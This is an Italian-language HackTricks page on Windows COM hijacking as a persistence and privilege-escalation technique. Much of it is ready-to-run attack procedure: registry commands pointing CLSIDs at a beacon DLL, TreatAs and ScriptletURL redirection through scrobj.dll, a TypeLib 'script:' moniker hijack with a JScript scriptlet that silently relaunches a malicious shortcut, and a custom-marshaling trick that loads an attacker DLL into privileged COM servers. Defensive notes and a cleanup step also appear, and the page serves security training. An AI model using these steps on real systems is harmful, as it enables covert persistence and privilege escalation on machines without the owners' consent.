# <span class="translation-source-anchor" id="com-hijacking"></span>Hijacking COM

{{#include ../../banners/hacktricks-training.md}}

### <span class="translation-source-anchor" id="searching-non-existent-com-components"></span>Ricerca di componenti COM inesistenti

Poiché i valori di HKCU possono essere modificati dagli utenti, il **dirottamento COM** può essere usato come **meccanismo di persistenza**. Con `procmon` è facile individuare le chiavi di registro COM cercate che non esistono ancora e che potrebbero essere create da un utente malintenzionato. Filtri classici:

- operazioni **RegOpenKey** .
- dove _Result_ è **NAME NOT FOUND**.
- e _Path_ termina con **InprocServer32**.

Varianti utili durante la ricerca:

- Cerca anche le chiavi **`LocalServer32`** mancanti. Alcune classi COM sono server fuori processo e avviano un EXE controllato da un utente malintenzionato invece di una DLL.
- Oltre a `InprocServer32`, cerca le operazioni di registro **`TreatAs`** e **`ScriptletURL`** . I contenuti di rilevamento recenti e le analisi del malware li segnalano spesso perché sono molto più rari delle normali registrazioni COM e quindi costituiscono indicatori ad alto valore.
- Quando cloni una registrazione in HKCU, copia il **`ThreadingModel`** legittimo da `HKLM\Software\Classes\CLSID\{CLSID}\InprocServer32`. L'uso del modello sbagliato spesso interrompe l'attivazione e rende evidente il dirottamento.<sup>[[3]](#references)</sup>
- Nei sistemi a 64 bit, esamina sia le visualizzazioni a 64 bit sia quelle a 32 bit (`procmon.exe` rispetto a `procmon64.exe`, `HKLM\Software\Classes` e `HKLM\Software\Classes\WOW6432Node`), perché le applicazioni a 32 bit potrebbero risolvere una registrazione COM diversa.

Dopo aver deciso quale COM inesistente impersonare, esegui i comandi seguenti. _Fai attenzione se decidi di impersonare un COM caricato ogni pochi secondi: potrebbe essere eccessivo._

```bash
New-Item -Path "HKCU:Software\Classes\CLSID" -Name "{AB8902B4-09CA-4bb6-B78D-A8F59079A8D5}"
New-Item -Path "HKCU:Software\Classes\CLSID\{AB8902B4-09CA-4bb6-B78D-A8F59079A8D5}" -Name "InprocServer32" -Value "C:\beacon.dll"
New-ItemProperty -Path "HKCU:Software\Classes\CLSID\{AB8902B4-09CA-4bb6-B78D-A8F59079A8D5}\InprocServer32" -Name "ThreadingModel" -Value "Both"
```

### <span class="translation-source-anchor" id="hijackable-task-scheduler-com-components"></span>Componenti COM di Utilità di pianificazione di Windows dirottabili

Le attività di Windows usano trigger personalizzati per chiamare oggetti COM e, poiché vengono eseguite tramite l'Utilità di pianificazione, è più facile prevedere quando verranno attivati.

<pre class="language-powershell"><code class="lang-powershell"># Show COM CLSIDs
$Tasks = Get-ScheduledTask

foreach ($Task in $Tasks)
{
  if ($Task.Actions.ClassId -ne $null)
  {
    if ($Task.Triggers.Enabled -eq $true)
    {
      $usersSid = "S-1-5-32-545"
      $usersGroup = Get-LocalGroup | Where-Object { $_.SID -eq $usersSid }

      if ($Task.Principal.GroupId -eq $usersGroup)
      {
        Write-Host "Task Name: " $Task.TaskName
        Write-Host "Task Path: " $Task.TaskPath
        Write-Host "CLSID: " $Task.Actions.ClassId
        Write-Host
      }
    }
  }
}

# Sample Output:
<strong># Task Name:  Example
</strong># Task Path:  \Microsoft\Windows\Example\
# CLSID:  {1936ED8A-BD93-3213-E325-F38D112938E1}
# [more like the previous one...]</code></pre>

Esaminando l'output, puoi selezionarne uno che verrà eseguito, ad esempio, **ogni volta che un utente accede** .

Ora, cercando il CLSID **{1936ED8A-BD93-3213-E325-F38D112938EF}** in **HKEY\CLASSES\ROOT\CLSID** e in HKLM e HKCU, di solito scoprirai che il valore non esiste in HKCU.

```bash
# Exists in HKCR\CLSID\
Get-ChildItem -Path "Registry::HKCR\CLSID\{1936ED8A-BD93-3213-E325-F38D112938EF}"

Name           Property
----           --------
InprocServer32 (default)      : C:\Windows\system32\some.dll
               ThreadingModel : Both

# Exists in HKLM
Get-Item -Path "HKLM:Software\Classes\CLSID\{01575CFE-9A55-4003-A5E1-F38D1EBDCBE1}" | ft -AutoSize

Name                                   Property
----                                   --------
{01575CFE-9A55-4003-A5E1-F38D1EBDCBE1} (default) : MsCtfMonitor task handler

# Doesn't exist in HKCU
PS C:\> Get-Item -Path "HKCU:Software\Classes\CLSID\{01575CFE-9A55-4003-A5E1-F38D1EBDCBE1}"
Get-Item : Cannot find path 'HKCU:\Software\Classes\CLSID\{01575CFE-9A55-4003-A5E1-F38D1EBDCBE1}' because it does not exist.
```

Quindi puoi semplicemente creare la voce HKCU e, ogni volta che l'utente accede, verrà eseguita la tua backdoor.

## <span class="translation-source-anchor" id="dangling-com-registrations-and-custom-marshaling"></span>Registrazioni COM orfane e marshaling personalizzato

Una registrazione COM a livello di computer può diventare un vettore per il posizionamento di DLL senza modificare il registro. Cerca un valore `InprocServer32` la cui DLL è assente e il cui percorso finale può essere creato o modificato da un utente con privilegi limitati. Posizionando una DLL con il nome esatto, qualsiasi processo che attiva il CLSID caricherà codice controllato dall'utente malintenzionato. Nell'esempio CrossDevice, il percorso registrato era `%PROGRAMDATA%\CrossDevice\CrossDevice.Streaming.Source.dll`, quindi un utente standard poteva creare la directory figlia mancante e la DLL.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="writable-plugin-maps-as-privileged-com-activation-paths"></span>Mappe di plug-in scrivibili come percorsi di attivazione COM privilegiati

Una mappa scrivibile da ID di plug-in a CLSID può consentire a un utente con privilegi inferiori di scegliere quale server COM in-process caricare per un servizio privilegiato, anche quando non è possibile modificare la registrazione della classe a livello di computer.<sup>[[8]](#references)[[9]](#references)</sup> Nel caso segnalato di `InstallService` in Windows 11, gli utenti standard potevano modificare `StaticPluginMap`; un ID di plug-in non integrato selezionava un CLSID che il servizio `LocalSystem` passava a `CoCreateInstance` con `CLSCTX_INPROC_SERVER` e `IID_IInstallServicePlugin`.<sup>[[8]](#references)[[9]](#references)</sup> La DLL registrata viene caricata nel processo del servizio anziché in un host COM separato.<sup>[[10]](#references)</sup>

Le condizioni rilevanti sono l'accesso effettivo in scrittura alla mappa, una richiesta al plug-in raggiungibile, e un percorso DLL `InprocServer32` controllabile dall'utente con privilegi inferiori.<sup>[[8]](#references)[[9]](#references)</sup> La registrazione CrossDevice menzionata sopra forniva la condizione relativa al percorso nel caso segnalato.<sup>[[8]](#references)[[9]](#references)</sup> Un oggetto plug-in funzionante deve esporre l'interfaccia richiesta, ma la DLL viene caricata prima che `CoCreateInstance` termini; il mancato supporto di tale interfaccia non esclude di per sé l'esecuzione di codice durante il caricamento.<sup>[[8]](#references)[[11]](#references)</sup> Questo percorso di dispatch del servizio differisce dal percorso basato su `IMarshal` illustrato sotto. Per la primitiva distinta relativa ai percorsi dei file, vedere [DLL Hijacking](dll-hijacking/).

### <span class="translation-source-anchor" id="imarshal-as-a-cross-process-dll-load-primitive"></span>`IMarshal` come primitiva per il caricamento di DLL tra processi

Di norma, COM rappresenta un puntatore a interfaccia con un `OBJREF` standard che rimanda il ricevente all'oggetto originale. Un oggetto che implementa `IMarshal` può invece produrre un `OBJREF` personalizzato. Il suo metodo `GetUnmarshalClass` fornisce il CLSID del codice che ricostruirà l'oggetto nel processo ricevente. Questo CLSID non deve necessariamente identificare l'oggetto originale. COM lo risolve come server in-process e carica la DLL registrata prima di invocare il metodo dell'interfaccia richiesta.<sup>[[5]](#references)[[6]](#references)[[7]](#references)</sup>

Un'implementazione malevola minimale deve solo sostituire il CLSID non risolto in `GetUnmarshalClass`.<sup>[[5]](#references)</sup>

```c
HRESULT STDMETHODCALLTYPE GetUnmarshalClass(
    REFIID riid, void *pv, DWORD dest_context,
    void *dest_context_ptr, DWORD flags, CLSID *clsid) override
{
    return CLSIDFromString(L"{DANGLING-CLSID}", clsid);
}
```

Inviare questo oggetto tramite un parametro di metodo sottoposto a proxy, ad esempio `[in] IUnknown *`. Un'altra opzione è `CoGetInstanceFromIStorage`, facendo sì che l'oggetto sottoposto a marshalling personalizzato implementi anche quanto basta di `IStorage` per superare i controlli locali. L'unmarshaling automatico nel server remoto risolve il CLSID sostituito, quindi il caricamento della DLL avviene prima dell'esecuzione del metodo di destinazione.<sup>[[5]](#references)</sup>

La primitiva non si limita alle registrazioni mancanti. Può anche costringere il ricevente a caricare una DLL esistente per l'unmarshaling personalizzato e mettere in evidenza bug nel relativo percorso di caricamento o unmarshaling.<sup>[[5]](#references)</sup>

La catena richiede tutte le seguenti condizioni:<sup>[[5]](#references)</sup>

1. Un CLSID visibile a livello di macchina punta a una DLL in-process mancante o sostituibile.
2. L'autore dell'attacco può collocare tale DLL nel percorso risolto.
3. Un server COM attivabile out-of-process viene eseguito al livello di privilegi desiderato.
4. Il server accetta il marshaling personalizzato ed espone una chiamata sottoposta a proxy che trasporta l'oggetto dell'autore dell'attacco oltre il confine del processo.

### <span class="translation-source-anchor" id="find-dangling-in-process-servers"></span>Individuare i server in-process non risolti

[OleViewDotNet](https://github.com/tyranid/oleviewdotnet) e [NtObjectManager](https://github.com/googleprojectzero/sandbox-attacksurface-analysis-tools) possono enumerare il database COM del computer e verificare ogni server tramite la normale risoluzione dei moduli Win32. È preferibile a `Test-Path`, perché alcune registrazioni contengono solo un nome file e si affidano al percorso di ricerca del loader.<sup>[[5]](#references)</sup>

```powershell
function Test-ComServer($Server) {
    try {
        Use-NtObject ($lib = Import-Win32Module -Path $Server -Flags AsDataFile) { $true }
    } catch { $false }
}

$db = Get-ComDatabase -LoadMode MachineOnly
$classes = Get-ComClass -Database $db -ServerType InProcServer32
$classes | Where-Object { -not (Test-ComServer $_.DefaultServer) } |
    Sort-Object DefaultServer | Select-Object Name, DefaultServer
```

Considerare il risultato un elenco di candidati, non una prova di sfruttabilità. Risolvi il percorso come farebbe il loader, quindi esamina la DACL del primo genitore esistente e della DLL prevista, se esiste già. Un file mancante è utile solo se l’autore dell’attacco può creare o sostituire il percorso che COM risolverà effettivamente.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="select-and-start-a-privileged-receiver"></span>Seleziona e avvia un ricevitore con privilegi elevati

Esamina le classi COM candidate per verificare `RunAs`, l’associazione a un servizio, le interfacce disponibili e i proxy RPC. Una classe configurata per `SYSTEM` ma non supportata da un servizio con nome potrebbe non riuscire all’attivazione diretta, perché RPCSS non può avviarla. In tal caso, cerca un trigger non privilegiato che avvii il relativo host, ad esempio un’attività pianificata eseguibile, e riproduci eventuali prerequisiti basati su eventi con nome o IPC che mantengono attivo il server.<sup>[[5]](#references)</sup>

Ad esempio, la catena vulnerabile Shell Create Object Handler avviava il proprio host creando l’evento globale previsto prima di invocare un’attività pianificata eseguibile dall’utente.<sup>[[5]](#references)</sup>

```powershell
$ev = New-NtEvent -Win32Path 'Global\ShellCreateObjectTaskReadyEvent' -InitialState $false
Start-ScheduledTask -TaskPath '\Microsoft\Windows\Shell\' -TaskName 'CreateObjectTask'
$ev.Wait()
$object = New-ComObject -Clsid '135fd325-45b7-4c30-89f8-4386961669f0'
```

Ricollega il riferimento all’oggetto risultante al relativo host e verifica sia l’identità sia i criteri di marshaling. Quindi enumera le interfacce e converti i relativi proxy in IDL per individuare un parametro di input, ad esempio `IUnknown *`, in grado di effettuare il marshaling dell’oggetto contraffatto.<sup>[[5]](#references)</sup>

```powershell
$objref = Get-ComObjRef -Object $object
Get-ComProcess -ProcessId $objref.ProcessId |
    Select-Object Name, User, CustomMarshalAllowed

Get-ComInterface -Object $object
Get-ComInterface -Name '<interface>' | ConvertTo-ComSourceCode -Parse
```

### <span class="translation-source-anchor" id="custom-marshaling-protections"></span>Protezioni contro il marshaling personalizzato

Un ricevitore idoneo non deve rifiutare i marshalers personalizzati non attendibili. Due protezioni a livello di processo sono `EOAC_NO_CUSTOM_MARSHAL` nelle capabilities passate a `CoInitializeSecurity` e `COMGLB_UNMARSHALING_POLICY_STRONG`, impostato tramite `IGlobalOptions::Set`. Con i simboli, lo stato corrispondente può essere esaminato in `combase!gCapabilities` e `combase!g_GLBOPT_UnmarshalingPolicy`; NtObjectManager espone il risultato come `CustomMarshalAllowed` quando il parser dei processi supporta la build di Windows in uso.<sup>[[5]](#references)</sup>

---

## <span class="translation-source-anchor" id="com-treatas-hijacking--scriptleturl"></span>Hijacking COM TreatAs + ScriptletURL

`TreatAs` consente di emulare un CLSID con un altro.<sup>[[4]](#references)</sup> Da una prospettiva offensiva, ciò significa che puoi lasciare intatto il CLSID originale, creare un secondo CLSID per utente che punti a `scrobj.dll`, e quindi reindirizzare il vero oggetto COM a quello malevolo con `HKCU\Software\Classes\CLSID\{Victim}\TreatAs`.

È utile quando:

- l’applicazione di destinazione istanzia già un CLSID stabile all’accesso o all’avvio dell’app
- vuoi un reindirizzamento limitato al registro invece di sostituire l’originale `InprocServer32`
- vuoi eseguire uno scriptlet `.sct` locale o remoto tramite il valore `ScriptletURL`

Flusso di lavoro di esempio (adattato dalle tecniche pubbliche di Atomic Red Team e da precedenti ricerche sull’abuso del registro COM):

```cmd
:: 1. Create a malicious per-user COM class backed by scrobj.dll
reg add "HKCU\Software\Classes\AtomicTest" /ve /t REG_SZ /d "AtomicTest" /f
reg add "HKCU\Software\Classes\AtomicTest\CLSID" /ve /t REG_SZ /d "{00000001-0000-0000-0000-0000FEEDACDC}" /f
reg add "HKCU\Software\Classes\CLSID\{00000001-0000-0000-0000-0000FEEDACDC}" /ve /t REG_SZ /d "AtomicTest" /f
reg add "HKCU\Software\Classes\CLSID\{00000001-0000-0000-0000-0000FEEDACDC}\InprocServer32" /ve /t REG_SZ /d "C:\Windows\System32\scrobj.dll" /f
reg add "HKCU\Software\Classes\CLSID\{00000001-0000-0000-0000-0000FEEDACDC}\InprocServer32" /v "ThreadingModel" /t REG_SZ /d "Apartment" /f
reg add "HKCU\Software\Classes\CLSID\{00000001-0000-0000-0000-0000FEEDACDC}\ScriptletURL" /ve /t REG_SZ /d "file:///C:/ProgramData/atomic.sct" /f

:: 2. Redirect a high-frequency CLSID to the malicious class
reg add "HKCU\Software\Classes\CLSID\{97D47D56-3777-49FB-8E8F-90D7E30E1A1E}\TreatAs" /ve /t REG_SZ /d "{00000001-0000-0000-0000-0000FEEDACDC}" /f
```

Notes:

- `scrobj.dll` legge il valore `ScriptletURL` ed esegue il file `.sct` referenziato; puoi quindi conservare il payload come file locale o scaricarlo da remoto tramite HTTP/HTTPS.
- `TreatAs` è particolarmente utile quando la registrazione COM originale è completa e stabile in HKLM, perché basta un piccolo reindirizzamento per utente invece di replicare l’intero albero.
- Per la convalida senza attendere il trigger naturale, puoi istanziare manualmente il ProgID/CLSID fittizio con `rundll32.exe -sta <ProgID-or-CLSID>` se la classe di destinazione supporta l’attivazione STA.

## <span class="translation-source-anchor" id="com-typelib-hijacking-script-moniker-persistence"></span>Hijacking della TypeLib COM (script: persistenza tramite moniker)

Le librerie dei tipi (TypeLib) definiscono le interfacce COM e vengono caricate tramite `LoadTypeLib()`. Quando viene creata un'istanza di un server COM, il sistema operativo può caricare anche la TypeLib associata consultando le chiavi del Registro di sistema in `HKCR\TypeLib\{LIBID}`. Se il percorso della TypeLib viene sostituito con un **moniker**, ad esempio `script:C:\...\evil.sct`, Windows esegue lo scriptlet quando risolve la TypeLib, ottenendo così una persistenza furtiva che si attiva quando vengono usati componenti comuni.

Questo comportamento è stato osservato con il controllo Microsoft Web Browser (caricato spesso da Internet Explorer, dalle app che incorporano WebBrowser e persino da `explorer.exe`).<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="steps-powershell"></span>Procedura (PowerShell)

1) Individua la TypeLib (LIBID) usata da un CLSID ad alta frequenza. Esempio di CLSID spesso sfruttato nelle catene malware: `{EAB22AC0-30C1-11CF-A7EB-0000C05BAE0B}` (Microsoft Web Browser).

```powershell
$clsid = '{EAB22AC0-30C1-11CF-A7EB-0000C05BAE0B}'
$libid = (Get-ItemProperty -Path "Registry::HKCR\\CLSID\\$clsid\\TypeLib").'(default)'
$ver   = (Get-ChildItem "Registry::HKCR\\TypeLib\\$libid" | Select-Object -First 1).PSChildName
"CLSID=$clsid  LIBID=$libid  VER=$ver"
```

2) Imposta il percorso della TypeLib per l'utente corrente su uno scriptlet locale usando il moniker `script:` (non sono necessari privilegi di amministratore):

```powershell
$dest = 'C:\\ProgramData\\Udate_Srv.sct'
New-Item -Path "HKCU:Software\\Classes\\TypeLib\\$libid\\$ver\\0\\win32" -Force | Out-Null
Set-ItemProperty -Path "HKCU:Software\\Classes\\TypeLib\\$libid\\$ver\\0\\win32" -Name '(default)' -Value "script:$dest"
```

3) Inserisci un semplice script JScript `.sct` che riavvii il payload principale (ad esempio un `.lnk` usato dalla catena iniziale):

```xml
<?xml version="1.0"?>
<scriptlet>
  <registration progid="UpdateSrv" classid="{F0001111-0000-0000-0000-0000F00D0001}" description="UpdateSrv"/>
  <script language="JScript">
    <![CDATA[
      try {
        var sh = new ActiveXObject('WScript.Shell');
        // Re-launch the malicious LNK for persistence
        var cmd = 'cmd.exe /K set X=1&"C:\\ProgramData\\NDA\\NDA.lnk"';
        sh.Run(cmd, 0, false);
      } catch(e) {}
    ]]>
  </script>
</scriptlet>
```

4) Attivazione: aprendo IE, un'applicazione che incorpora il controllo WebBrowser o persino durante le normali attività di Explorer, la TypeLib verrà caricata e lo scriptlet eseguito, riattivando la catena all'accesso o al riavvio.

Pulizia
```powershell
# Remove the per-user TypeLib hijack
Remove-Item -Recurse -Force "HKCU:Software\\Classes\\TypeLib\\$libid\\$ver" 2>$null
# Delete the dropped scriptlet
Remove-Item -Force 'C:\\ProgramData\\Udate_Srv.sct' 2>$null
```

Note
- Puoi applicare la stessa logica ad altri componenti COM ad alta frequenza; risolvi sempre prima il `LIBID` effettivo da `HKCR\CLSID\{CLSID}\TypeLib`.
- Nei sistemi a 64 bit puoi anche creare la sottochiave `win64` per i consumer a 64 bit.

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Dirottare la TypeLib: una nuova tecnica di persistenza COM (CICADA8)](https://cicada-8.medium.com/hijack-the-typelib-new-com-persistence-technique-32ae1d284661)
- [2] [Check Point Research – Campagna ZipLine: un sofisticato attacco di phishing che prende di mira aziende statunitensi](https://research.checkpoint.com/2025/zipline-phishing-campaign/)
- [3] [Una nuova analisi del dirottamento COM (SpecterOps)](https://specterops.io/blog/2025/05/28/revisiting-com-hijacking/)
- [4] [Chiave CLSID (Microsoft Learn)](https://learn.microsoft.com/en-us/windows/win32/com/clsid-key-hklm)
- [5] [Project Zero - Tecniche di sfruttamento di Windows: registrazioni di oggetti COM non più validi](https://projectzero.google/2026/09/windows-dangling-com.html)
- [6] [Microsoft Learn - Interfaccia IMarshal](https://learn.microsoft.com/en-us/windows/win32/api/objidl/nn-objidl-imarshal)
- [7] [Specifiche aperte Microsoft - MS-DCOM OBJREF](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-dcom/fe6c5e46-adf8-4e34-a8de-3f756c875f31)
- [8] [PoC e approfondimento tecnico di Dark Elevator (califio)](https://github.com/califio/publications/tree/main/MADBugs/windows-CVE-2026-50343)
- [9] [Dark Elevator: elevazione dei privilegi locali tramite il servizio di installazione di Windows (calif.io)](https://blog.calif.io/p/dark-elevator-windows-install-service)
- [10] [Enumerazione CLSCTX (Microsoft Learn)](https://learn.microsoft.com/en-us/windows/win32/api/wtypesbase/ne-wtypesbase-clsctx)
- [11] [Funzione CoCreateInstance (Microsoft Learn)](https://learn.microsoft.com/en-us/windows/win32/api/combaseapi/nf-combaseapi-cocreateinstance)

{{#include ../../banners/hacktricks-training.md}}

